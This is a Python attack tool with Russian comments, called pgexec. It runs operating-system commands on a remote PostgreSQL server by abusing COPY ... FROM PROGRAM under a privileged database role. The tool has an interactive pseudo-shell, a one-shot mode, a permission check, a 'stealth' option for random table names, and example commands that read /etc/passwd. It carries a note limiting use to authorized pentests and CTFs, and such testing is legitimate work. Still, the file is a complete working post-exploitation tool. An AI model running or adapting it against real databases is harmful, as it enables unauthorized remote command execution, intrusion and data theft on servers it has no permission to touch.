#!/usr/bin/env python3
"""
pgexec — выполнение команд ОС на удалённом PostgreSQL-сервере через COPY ... FROM PROGRAM.

Сценарий: узел с PostgreSQL недоступен напрямую по сети (reverse-shell не сделать),
но до БД можно достучаться по 5432 (или через пивот). Если у роли есть право
pg_execute_server_program (или она суперюзер), выполняем команды на сервере БД:

    DROP TABLE IF EXISTS cmd_exec;
    CREATE TABLE cmd_exec (id serial primary key, output text);
    COPY cmd_exec (output) FROM PROGRAM '<command> 2>&1';
    SELECT output FROM cmd_exec ORDER BY id;

Команда выполняется от ОС-пользователя, под которым работает PostgreSQL
(обычно postgres). Вывод читается обратно по тому же соединению.

Использовать ТОЛЬКО на разрешённых пентестах / CTF.
"""

import argparse
import getpass
import os
import random
import string
import sys

try:
    import readline  # история/редактирование в интерактивном режиме
except ImportError:
    readline = None

try:
    import psycopg2
    from psycopg2 import sql
except ImportError:
    sys.exit("[!] Не найден psycopg2. Установите: pip3 install psycopg2-binary")

VERSION = "1.0.0"
DEFAULT_TABLE = "cmd_exec"

# --- цвета (опционально) ----------------------------------------------------
class C:
    reset = "\x1b[0m"
    red = "\x1b[31m"
    green = "\x1b[32m"
    yellow = "\x1b[33m"
    cyan = "\x1b[36m"
    dim = "\x1b[2m"


USE_COLOR = True


def color(text, code):
    if not USE_COLOR:
        return text
    return code + text + C.reset


def ok(s):
    return color(s, C.green)


def warn(s):
    return color(s, C.yellow)


def err(s):
    return color(s, C.red)


def info(s):
    return color(s, C.cyan)


def dim(s):
    return color(s, C.dim)


# --- helpers -----------------------------------------------------------------
def random_table():
    return "pg_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))


def shell_quote(s):
    """Заключить строку в одинарные кавычки для sh, экранируя внутренние '."""
    return "'" + s.replace("'", "'\\''") + "'"


def build_command(command, timeout, merge_stderr):
    cmd = command
    if merge_stderr:
        cmd += " 2>&1"
    if timeout and timeout > 0:
        # timeout оборачивает ВСЮ команду целиком
        cmd = "timeout %d sh -c %s" % (int(timeout), shell_quote(cmd))
    return cmd


# --- подключение -------------------------------------------------------------
def connect(args):
    kwargs = {}
    if args.connect_timeout:
        kwargs["connect_timeout"] = args.connect_timeout

    password = args.password
    if password == "__PROMPT__":
        password = getpass.getpass("Password: ")

    if args.dsn:
        conn = psycopg2.connect(args.dsn, password=password, **kwargs)
    else:
        conn = psycopg2.connect(
            host=args.host,
            port=args.port,
            dbname=args.dbname,
            user=args.user,
            password=password,
            sslmode=args.sslmode,
            **kwargs,
        )
    conn.autocommit = True
    return conn


def conn_summary(conn):
    d = conn.get_dsn_parameters()
    user = d.get("user") or "?"
    host = d.get("host") or "?"
    port = d.get("port") or "?"
    db = d.get("dbname") or "?"
    return user, host, port, db


# --- работа с таблицей и командами ------------------------------------------
def ensure_table(conn, table):
    cur = conn.cursor()
    try:
        cur.execute(sql.SQL("DROP TABLE IF EXISTS {}").format(sql.Identifier(table)))
        cur.execute(
            sql.SQL("CREATE TABLE {} (id serial primary key, output text)").format(
                sql.Identifier(table)
            )
        )
    finally:
        cur.close()


def run_command(conn, table, command, timeout=0, merge_stderr=True):
    """Выполнить command через COPY FROM PROGRAM и вернуть stdout."""
    cmd = build_command(command, timeout, merge_stderr)
    cur = conn.cursor()
    try:
        cur.execute(
            sql.SQL("COPY {} (output) FROM PROGRAM {}").format(
                sql.Identifier(table), sql.Literal(cmd)
            )
        )
        cur.execute(
            sql.SQL("SELECT output FROM {} ORDER BY id").format(sql.Identifier(table))
        )
        rows = cur.fetchall()
    finally:
        cur.close()
    return "\n".join(r[0] for r in rows)


def print_exec_error(e):
    msg = str(e)
    print(err("[-] Ошибка: ") + msg, file=sys.stderr)
    low = msg.lower()
    if "permission denied" in low or "must be superuser" in low or "pg_execute_server_program" in low:
        print(
            warn("[!] Похоже, у роли нет права pg_execute_server_program / суперюзера."),
            file=sys.stderr,
        )
    if "program" in low:
        print(
            dim("[i] COPY ... FROM PROGRAM доступен с PostgreSQL 9.3+; на 11+ нужно право pg_execute_server_program."),
            file=sys.stderr,
        )


# --- баннер / help -----------------------------------------------------------
def banner(conn, table):
    user, host, port, db = conn_summary(conn)
    print(dim("=" * 58))
    print(info("pgexec") + dim(f" v{VERSION} — PostgreSQL COPY FROM PROGRAM exec"))
    print(dim("  host: ") + f"{host}:{port}" + dim("  db: ") + f"{db}" + dim("  user: ") + f"{user}")
    print(dim("  table: ") + f"{table}")
    print(dim("  команды выполняются от ОС-пользователя сервера PostgreSQL"))
    print(dim("=" * 58))


def print_help():
    print(
        """
Встроенные команды:
  help / ?              эта справка
  exit / quit / \\q     выход
  clear / recreate      пересоздать временную таблицу
  reconnect             переподключиться к БД
  timeout <сек>|off     лимит на выполнение (GNU timeout), напр. timeout 30
  table <имя>           сменить имя временной таблицы
  stderr on|off         подмешивать stderr к выводу (по умолчанию on)

Всё остальное выполняется как команда ОС через COPY ... FROM PROGRAM.
Примеры:
  id; whoami; uname -a
  ls -la /tmp
  cat /etc/passwd | head -5
"""
    )


# --- режимы ------------------------------------------------------------------
def run_check(args):
    try:
        conn = connect(args)
    except psycopg2.Error as e:
        print(err("[-] Не удалось подключиться: ") + str(e), file=sys.stderr)
        return 2

    user, host, port, db = conn_summary(conn)
    print(info("[*] Подключено: ") + f"{user}@{host}:{port}/{db}")
    table = args.table
    try:
        ensure_table(conn, table)
        out = run_command(conn, table, "id", args.timeout, not args.stderr_separate)
        print(ok("[+] COPY FROM PROGRAM работает, вывод команды 'id':"))
        print(out or dim("(пустой вывод)"))
        return 0
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1
    finally:
        try:
            conn.close()
        except Exception:
            pass


def run_one_shot(args):
    conn = connect(args)
    try:
        ensure_table(conn, args.table)
        out = run_command(
            conn, args.table, args.command, args.timeout, not args.stderr_separate
        )
        if out:
            print(out)
        else:
            print(dim("[+] (пустой вывод)"))
        return 0
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1
    finally:
        conn.close()


def run_interactive(args):
    conn = connect(args)
    table = args.table
    timeout = args.timeout
    merge_stderr = not args.stderr_separate

    if not args.no_banner:
        banner(conn, table)
    ensure_table(conn, table)

    while True:
        prompt = color(f"pgexec({table})> ", C.cyan)
        try:
            line = input(prompt)
        except EOFError:
            print()
            break
        except KeyboardInterrupt:
            print()
            continue

        line = line.strip()
        if not line:
            continue

        parts = line.split(None, 1)
        verb = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        if verb in ("exit", "quit", "\\q"):
            break
        if verb in ("help", "?"):
            print_help()
            continue
        if verb in ("clear", "recreate"):
            try:
                ensure_table(conn, table)
                print(ok(f"[+] таблица {table} пересоздана"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "reconnect":
            try:
                conn.close()
            except Exception:
                pass
            try:
                conn = connect(args)
                ensure_table(conn, table)
                print(ok("[+] подключение пересоздано"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "timeout":
            if arg.strip().lower() in ("", "off", "0"):
                timeout = 0
                print(info("[i] timeout выключен"))
            else:
                try:
                    timeout = int(arg)
                    print(info(f"[i] timeout = {timeout}с"))
                except ValueError:
                    print(err("[-] timeout <сек>|off"))
            continue
        if verb == "table":
            if arg.strip():
                table = arg.strip()
            try:
                ensure_table(conn, table)
                print(ok(f"[+] используется таблица {table}"))
            except psycopg2.Error as e:
                print_exec_error(e)
            continue
        if verb == "stderr":
            v = arg.strip().lower()
            if v in ("on", "1", "yes"):
                merge_stderr = True
            elif v in ("off", "0", "no"):
                merge_stderr = False
            else:
                print(err("[-] stderr on|off"))
                continue
            print(info(f"[i] stderr -> stdout: {merge_stderr}"))
            continue

        # обычная команда
        try:
            out = run_command(conn, table, line, timeout, merge_stderr)
        except psycopg2.Error as e:
            print_exec_error(e)
            continue

        if out:
            print(out)
        else:
            print(dim("[+] (пустой вывод)"))

    conn.close()
    return 0


# --- main --------------------------------------------------------------------
def main():
    global USE_COLOR

    p = argparse.ArgumentParser(
        description="Выполнение команд ОС через PostgreSQL COPY FROM PROGRAM (authorized pentest only)",
        epilog="Примеры:\n"
        "  %(prog)s -H 10.10.10.5 -U postgres -W -c 'id'\n"
        "  %(prog)s 'postgresql://postgres:pass@10.10.10.5:5432/postgres'\n"
        "  %(prog)s -H 10.10.10.5 -U postgres -W -t cmd_exec   # интерактивный режим\n",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    p.add_argument("dsn", nargs="?", help="строка подключения (postgresql://user:pass@host:port/db)")
    p.add_argument("-H", "--host", default=None, help="хост PostgreSQL")
    p.add_argument("-p", "--port", type=int, default=5432, help="порт (по умолчанию 5432)")
    p.add_argument("-U", "--user", default=None, help="пользователь БД")
    p.add_argument("-W", "--password", nargs="?", const="__PROMPT__", default=None,
                   help="пароль; без значения — спросить интерактивно (можно через PGPASSWORD/.pgpass)")
    p.add_argument("-d", "--dbname", default="postgres", help="имя БД (по умолчанию postgres)")
    p.add_argument("--sslmode", default="prefer", help="sslmode (по умолчанию prefer)")
    p.add_argument("--connect-timeout", type=int, default=10, help="таймаут подключения, сек (по умолчанию 10)")
    p.add_argument("-c", "--command", help="выполнить одну команду и выйти")
    p.add_argument("-t", "--table", default=DEFAULT_TABLE, help="имя временной таблицы (по умолчанию cmd_exec)")
    p.add_argument("--random-table", action="store_true", help="использовать случайное имя таблицы (стелс)")
    p.add_argument("--timeout", type=int, default=0, help="обернуть команду в GNU timeout <сек>")
    p.add_argument("--stderr-separate", action="store_true", help="не подмешивать stderr к stdout")
    p.add_argument("--check", action="store_true", help="проверить подключение и право COPY FROM PROGRAM, затем выйти")
    p.add_argument("--no-banner", action="store_true", help="не печатать баннер")
    p.add_argument("--no-color", action="store_true", help="отключить цвета")
    args = p.parse_args()

    USE_COLOR = not args.no_color

    if args.random_table:
        args.table = random_table()

    # если DSN не задан и нет хоста — по умолчанию localhost
    if not args.dsn and not args.host:
        args.host = os.environ.get("PGHOST", "127.0.0.1")

    try:
        if args.check:
            return run_check(args)
        if args.command:
            return run_one_shot(args)
        return run_interactive(args)
    except psycopg2.OperationalError as e:
        print(err("[-] Ошибка подключения: ") + str(e), file=sys.stderr)
        return 2
    except psycopg2.Error as e:
        print_exec_error(e)
        return 1


if __name__ == "__main__":
    sys.exit(main())
